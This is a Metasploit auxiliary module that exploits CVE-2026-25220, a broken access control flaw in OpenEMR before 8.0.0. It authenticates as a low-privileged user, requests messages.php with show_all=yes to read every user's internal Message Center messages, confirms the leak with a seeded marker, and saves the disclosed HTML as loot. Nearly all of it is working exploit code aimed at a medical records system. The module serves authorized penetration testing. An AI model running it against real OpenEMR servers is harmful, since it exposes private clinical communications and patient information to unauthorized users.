##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message Center Cross-User Disclosure via show_all',
        'Description' => %q{
          Broken access control / information disclosure (CWE-639) in OpenEMR prior to
          8.0.0. The endpoint interface/main/messages/messages.php passes the GET
          parameter show_all directly to getPnotesByUser(); show_all=yes matches
          assigned_to LIKE '_%' (all users) with no admin ACL check on the data fetch
          (the admin/super check only hides the "Show All" link in the UI). Any
          authenticated user can therefore read every user's internal Message Center
          messages via messages.php?show_all=yes.

          This module authenticates as a low-privileged user, performs a differential
          check (a seeded admin-owned message is invisible under show_all=no but visible
          under show_all=yes), and reports the disclosed cross-user data as proof of the
          authorization bypass. The check is read-only.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'         # module amender
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25220']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptString.new('MARKER', [false, 'Unique marker seeded in an admin-owned message to confirm disclosure', 'AMNDRLEAKx7'])
      ]
    )
  end

  # Seed the PHP session by hitting the login screen, capturing the initial cookie jar.
  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    unless res
      # Fall back to the classic login screen path.
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
        'vars_get' => { 'site' => datastore['SITE'] }
      )
    end

    return nil unless res

    res.get_cookies
  end

  # Authenticate. Returns the finalized (post-token_main) cookie jar or nil on failure.
  def do_login(cookies)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'cookie' => cookies,
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response from login request')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected login response code: #{res.code}")
      return nil
    end

    location = res.headers['Location'].to_s

    # Detect failure by redirect/body markers, never by status code alone.
    if location =~ /login_screen\.php/i || res.body.to_s =~ /login_screen\.php/i || res.body.to_s =~ /authentication/i
      print_error('Authentication failed (redirected back to login screen)')
      return nil
    end

    # Session id rotates after login -- refresh the jar.
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    # Two-phase login (OpenEMR 7.0.3+): must fetch main.php?token_main to finalize.
    if location =~ /token_main/i
      fin = send_request_cgi(
        'method' => 'GET',
        'uri' => location,
        'cookie' => cookies
      )
      if fin
        fin_cookies = fin.get_cookies
        cookies = fin_cookies unless fin_cookies.nil? || fin_cookies.empty?
      end
    else
      print_warning('Login redirect did not contain token_main; session may not finalize (older OpenEMR?)')
    end

    cookies
  end

  # Fetch the Message Center with a given show_all value. Returns the response body or nil.
  def fetch_messages(cookies, show_all)
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'messages', 'messages.php'),
      'vars_get' => {
        'site' => datastore['SITE'],
        'show_all' => show_all
      },
      'cookie' => cookies
    )

    return nil unless res

    body = res.body.to_s

    if body =~ /Site ID is missing/i
      print_error('Site ID is missing from session data (SITE option wrong or session not seeded)')
      return nil
    end

    if body =~ /login_screen\.php/i || body =~ /session timeout/i
      print_error("Session not authenticated for show_all=#{show_all} (redirected to login/timeout)")
      return nil
    end

    body
  end

  def run
    marker = datastore['MARKER'].to_s
    if marker.empty?
      print_error('MARKER is required to confirm cross-user disclosure')
      return
    end

    cookies = seed_session
    if cookies.nil?
      print_error('Could not reach OpenEMR to seed a session')
      return
    end

    cookies = do_login(cookies)
    return if cookies.nil?

    print_good("Authenticated as low-privileged user '#{datastore['USERNAME']}'")

    # Baseline: the seeded admin-owned message must NOT be visible without show_all.
    baseline = fetch_messages(cookies, 'no')
    return if baseline.nil?

    if baseline.include?(marker)
      print_status("Marker '#{marker}' already visible under show_all=no; cannot prove a cross-user boundary (owned by this user?)")
      return
    end

    # Exploit: show_all=yes should disclose other users' messages.
    leaked = fetch_messages(cookies, 'yes')
    return if leaked.nil?

    unless leaked.include?(marker)
      print_error("Marker '#{marker}' not disclosed under show_all=yes; target does not appear vulnerable (patched >= 8.0.0 or no seeded message)")
      return
    end

    print_good("Cross-user disclosure confirmed: admin-owned message marker '#{marker}' is readable by low-priv user via messages.php?show_all=yes")
    print_good('CVE-2026-25220 authorization bypass (CWE-639) present: show_all=no hides the message, show_all=yes discloses it.')

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Message Center Cross-User Disclosure (CVE-2026-25220)',
      refs: references,
      info: "Low-priv user '#{datastore['USERNAME']}' read admin-owned message containing marker '#{marker}' via show_all=yes"
    )

    loot_path = store_loot(
      'openemr.message_center.disclosure',
      'text/html',
      rhost,
      leaked,
      'openemr_messages_show_all.html',
      'OpenEMR Message Center cross-user disclosure (show_all=yes)'
    )
    print_good("Disclosed Message Center content saved to #{loot_path}")
  end
end